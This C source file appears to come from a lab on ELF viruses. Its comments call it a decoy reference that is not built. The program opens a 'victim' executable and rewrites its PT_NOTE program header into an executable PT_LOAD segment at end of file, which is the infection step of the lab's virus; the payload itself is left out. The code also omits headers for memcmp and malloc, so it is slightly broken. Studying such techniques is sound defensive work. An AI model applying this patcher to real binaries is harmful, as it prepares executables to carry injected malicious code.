/* elfscan_template.c — DECOY reference scanner (C).
 * A textbook PT_NOTE->PT_LOAD patcher written against <elf.h>. Looks like the
 * "obvious" way to do this job, but the lab's Makefile does NOT build it:
 * the working tool is midrashim_virus.asm (raw syscalls, no libc).
 * Kept here as documentation of the phdr layout the virus exploits.
 */
#include <elf.h>
#include <fcntl.h>
#include <stdio.h>
#include <unistd.h>

#define FAR_ADDR 0xC000000UL

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "usage: %s victim\n", argv[0]); return 1; }
    int fd = open(argv[1], O_RDWR);
    if (fd < 0) { perror("open"); return 9; }

    Elf64_Ehdr eh;
    if (pread(fd, &eh, sizeof eh, 0) != (ssize_t)sizeof eh ||
        memcmp(eh.e_ident, ELFMAG, SELFMAG) != 0 ||
        eh.e_type != ET_EXEC) { close(fd); return 2; }

    size_t nph = eh.e_phnum;
    Elf64_Phdr *ph = malloc(nph * sizeof(Elf64_Phdr));
    pread(fd, ph, nph * sizeof(Elf64_Phdr), eh.e_phoff);
    off_t sz = lseek(fd, 0, SEEK_END);

    for (size_t i = 0; i < nph; i++) {
        if (ph[i].p_type == PT_NOTE) {
            /* THE patch: NOTE slot becomes an RX LOAD at EOF. */
            ph[i].p_type   = PT_LOAD;
            ph[i].p_flags  = PF_R | PF_X;
            ph[i].p_offset = (Elf64_Off)sz;
            ph[i].p_vaddr  = FAR_ADDR + (Elf64_Addr)sz;
            ph[i].p_paddr  = FAR_ADDR + (Elf64_Addr)sz;
            ph[i].p_filesz = 0;      /* filled by the real virus's payload */
            ph[i].p_memsz  = 0;
            ph[i].p_align  = 0x1000;
            break;
        }
    }
    pwrite(fd, &eh, sizeof eh, 0);
    pwrite(fd, ph, nph * sizeof(Elf64_Phdr), eh.e_phoff);
    close(fd);
    return 0;
}
